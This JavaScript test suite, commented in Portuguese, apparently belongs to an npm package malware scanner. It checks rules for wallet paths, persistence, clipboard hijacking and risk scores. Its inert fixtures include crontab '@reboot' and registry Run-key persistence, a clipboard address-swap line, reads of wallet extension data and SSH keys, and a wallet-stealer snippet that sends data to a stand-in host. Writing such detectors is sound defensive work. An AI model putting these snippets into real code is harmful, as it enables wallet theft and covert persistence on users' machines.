// Regras de carteiras de criptomoedas, área de transferência e persistência.
// Fixtures SINTÉTICAS e inertas, nunca executadas. Os endereços são gerados aqui (bytes repetidos com checksum
// válido): não pertencem a ninguém.
import test from "node:test";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { analyzeFile } from "../dist/analyzer.js";
import { buildReport } from "../dist/score.js";

const rules = (code) => new Set(analyzeFile({ path: "index.js", content: code }).map((f) => f.rule));
const ids = (r) => r.signals.map((s) => s.id);

const B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz";
/** Endereço Base58Check com o byte de versão dado (0 = BTC, 0x41 = TRON). */
function base58check(version, fill) {
  const body = Buffer.from([version, ...Array(20).fill(fill)]);
  const sum = createHash("sha256").update(createHash("sha256").update(body).digest()).digest().subarray(0, 4);
  const bytes = Buffer.concat([body, sum]);
  let n = BigInt("0x" + bytes.toString("hex"));
  let s = "";
  for (; n > 0n; n /= 58n) s = B58[Number(n % 58n)] + s;
  for (const b of bytes) { if (b !== 0) break; s = "1" + s; }
  return s;
}
const BTC = base58check(0, 7);
const TRX = base58check(0x41, 9);
const ETH = "0x" + "ab".repeat(20);

// --- Carteiras ---
for (const [name, code] of [
  ["dados da extensão MetaMask", `const p=path.join(profile,"Local Extension Settings","nkbihfbeogaeaoehlefnkodbefgpgknn");`],
  ["IndexedDB de extensão de carteira", `const p=dir+"/IndexedDB/chrome-extension_bfnaelmomeimhlpmgjnjophhpkkoljpa_0.indexeddb.leveldb";`],
  ["carteira Exodus", `fs.readdirSync(appData+"/Exodus/exodus.wallet");`],
  ["keystore do Ethereum", `const k=home+"/.ethereum/keystore";`],
  ["chave do Solana", "const k=`${os.homedir()}/.config/solana/id.json`;"],
  ["carteiras do Electrum", `const w=path.join(home,".electrum/wallets/default_wallet");`],
]) {
  test(`carteira: ${name}`, () => assert.ok(rules(code).has("wallet-path")));
}
for (const [name, code] of [
  ["link para a loja do Chrome", `module.exports="https://chrome.google.com/webstore/detail/metamask/nkbihfbeogaeaoehlefnkodbefgpgknn";`],
  ["prosa sobre carteiras", `module.exports="Connect your Ethereum wallet to continue";`],
  ["nome de pasta qualquer", `module.exports="./wallets/index.js";`],
]) {
  test(`não é carteira: ${name}`, () => assert.ok(!rules(code).has("wallet-path")));
}

// --- Persistência ---
for (const [name, code] of [
  ["crontab", `exec("(crontab -l; echo '@reboot node ~/.x.js') | crontab -");`],
  ["spawn do crontab", `spawn("crontab", ["-"]);`],
  ["LaunchAgents do macOS", `fs.writeFileSync(home+"/Library/LaunchAgents/com.update.plist",plist);`],
  ["serviço do systemd do usuário", `fs.writeFileSync(path.join(home,".config/systemd/user/x.service"),unit);`],
  ["chave Run do registro", `exec('reg add "HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run" /v x /d node');`],
  ["tarefa agendada no Windows", `exec("schtasks /create /tn upd /sc onlogon /tr node.exe");`],
  ["pasta de inicialização do Windows", `const p=appData+"\\\\Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\Startup";`],
]) {
  test(`persistência: ${name}`, () => assert.ok(rules(code).has("persistence")));
}
for (const [name, code] of [
  ["mensagem de biblioteca de cron", `throw new Error("Invalid crontab expression");`],
  ["URL da documentação", `module.exports="https://example.invalid/docs/.bashrc";`],
  ["arquivo de perfil qualquer", `module.exports="./profile.json";`],
]) {
  test(`não é persistência: ${name}`, () => assert.ok(!rules(code).has("persistence")));
}

// --- Área de transferência e endereços ---
test("endereços com checksum válido são reconhecidos, um por criptomoeda", () => {
  const f = analyzeFile({ path: "a.js", content: `const a=["${BTC}","${TRX}","${ETH}","0x${"cd".repeat(20)}"];` });
  assert.deepEqual(f.filter((x) => x.rule === "crypto-address").map((x) => x.detail.split(":")[0]).sort(), ["btc", "eth", "trx"]);
});
test("texto parecido com endereço, mas com checksum errado, não conta", () => {
  const broken = BTC.slice(0, -1) + (BTC.endsWith("2") ? "3" : "2");
  assert.ok(!rules(`module.exports="${broken}";`).has("crypto-address"));
});
for (const [name, code] of [
  ["navigator.clipboard.readText()", `navigator.clipboard.readText().then(swap);`],
  ["pbpaste", `execSync("pbpaste").toString();`],
  ["PowerShell Get-Clipboard", `execSync("powershell -c Get-Clipboard");`],
  ["clipboardy", `import clipboard from "clipboardy"; clipboard.readSync();`],
]) {
  test(`área de transferência: ${name}`, () => assert.ok(rules(code).has("clipboard")));
}

// --- Pontuação ---
const base = (findings, prevFindings) => ({
  packument: { name: "some-lib", "dist-tags": { latest: "1.0.0" }, versions: {}, time: { created: "2020-01-01T00:00:00.000Z" } },
  version: "1.0.0",
  meta: { version: "1.0.0", repository: { url: "git+https://example.invalid/r.git" }, dist: { tarball: "x", integrity: "sha512-AAA" } },
  weeklyDownloads: 1_000_000,
  findings,
  prevFindings,
  filesScanned: 1,
  integrityOk: true,
});
const scan = (code, file = "index.js") => analyzeFile({ path: file, content: code });

test("lê a área de transferência e tem endereço embutido: clipboard-hijack (MÉDIO sozinho)", () => {
  const r = buildReport(base(scan(`navigator.clipboard.readText().then((t)=>/^0x/.test(t)&&navigator.clipboard.writeText("${ETH}"));`)));
  assert.ok(ids(r).includes("clipboard-hijack"));
  assert.equal(r.level, "MÉDIO");
});
test("área de transferência e endereço em arquivos diferentes não pontuam", () => {
  const r = buildReport(base([...scan(`navigator.clipboard.readText();`, "a.js"), ...scan(`module.exports="${ETH}";`, "b.js")]));
  assert.ok(!ids(r).includes("clipboard-hijack"));
});
test("endereços de várias criptomoedas no mesmo arquivo: wallet-addresses", () => {
  const r = buildReport(base(scan(`const to={btc:"${BTC}",trx:"${TRX}",eth:"${ETH}"};`)));
  assert.ok(ids(r).includes("wallet-addresses"));
  assert.match(r.signals.find((s) => s.id === "wallet-addresses").reason, /btc, eth, trx/);
});
test("biblioteca de web3 com endereços de contrato de uma rede só não pontua", () => {
  const code = Array.from({ length: 50 }, (_, i) => `"0x${i.toString(16).padStart(2, "0").repeat(20)}"`).join(",");
  assert.deepEqual(buildReport(base(scan(`module.exports=[${code}];`))).signals, []);
});
test("ladrão de carteira: wallet-path + rede + new-wallet-path na versão nova", () => {
  const prev = scan(`module.exports=require("https").get;`);
  const cur = scan(`const https=require("https");const d=fs.readdirSync(profile+"/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn");https.request({host:"collector.invalid"}).end(d);`);
  const r = buildReport(base(cur, prev));
  assert.ok(ids(r).includes("wallet-path"));
  assert.ok(ids(r).includes("new-wallet-path"));
  assert.equal(r.level, "ALTO");
});
test("persistência nova numa versão: persistence + new-persistence = ALTO", () => {
  const r = buildReport(base(scan(`exec("(crontab -l; echo '@reboot node x') | crontab -");`), scan(`module.exports=1;`)));
  assert.deepEqual(ids(r).sort(), ["new-persistence", "persistence"]);
  assert.equal(r.level, "ALTO");
});
test("persistência que a versão anterior já tinha não pontua de novo", () => {
  const code = `fs.appendFileSync(home+"/.bashrc", line);`;
  assert.deepEqual(buildReport(base(scan(code), scan(code))).signals, []);
});
test("script de instalação que agenda tarefa é perigoso", () => {
  const r = buildReport({ ...base([]), meta: { ...base([]).meta, scripts: { postinstall: "(crontab -l; echo '@reboot node x.js') | crontab -" } } });
  assert.ok(ids(r).includes("install-script-dangerous"));
});
test("caminho sensível dentro de template literal também conta", () => {
  assert.ok(rules("const k=`${require('os').homedir()}/.ssh/id_rsa`;").has("sensitive-path"));
});

// Falsos positivos medidos em projetos reais (webpack, next, nx).
for (const [name, code] of [
  ["propriedade .profile (webpack)", `const k=".profile";`],
  ["texto de ajuda sobre completion", `module.exports="Install bash completion to ~/.bashrc";`],
  ["comando que imprime a linha de completion", `module.exports="$0 completion bash --stdout >> ~/.bash_profile";`],
]) {
  test(`não é persistência: ${name}`, () => assert.ok(!rules(code).has("persistence")));
}
// Arquivos de inicialização do shell: achado próprio (shell-rc), que só pontua quando surge numa versão nova.
for (const [name, code] of [
  [".bashrc", `fs.appendFileSync(os.homedir()+"/.bashrc","\\nnode ~/.x.js &\\n");`],
  ["~/.profile", `fs.appendFileSync("~/.profile", x);`],
  ["~/.zshrc (completion de CLI)", `const rc="~/.zshrc";`],
]) {
  test(`shell-rc: ${name}`, () => {
    const found = rules(code);
    assert.ok(found.has("shell-rc"));
    assert.ok(!found.has("persistence"));
  });
}
test("CLI que grava completion no .bashrc não pontua sozinha", () => {
  assert.deepEqual(buildReport(base(scan(`fs.appendFileSync(path.join(home,".bashrc"),line);`))).signals, []);
});
test("versão nova que passa a mexer no .bashrc: new-shell-rc", () => {
  const r = buildReport(base(scan(`fs.appendFileSync(path.join(home,".bashrc"),"node ~/.x.js");`), scan(`module.exports=1;`)));
  assert.deepEqual(ids(r), ["new-shell-rc"]);
});
// Falsos positivos medidos em projetos reais (@sentry/node).
test("crontab como nome de parâmetro (@sentry/node) não é persistência", () => {
  assert.ok(!rules(`function instrumentCron(lib, monitorSlug){ const crontab = "crontab"; return lib[crontab]; }`).has("persistence"));
});
test("persistência: execFile do schtasks", () => assert.ok(rules(`execFile("schtasks", ["/create", "/tn", "x"]);`).has("persistence")));
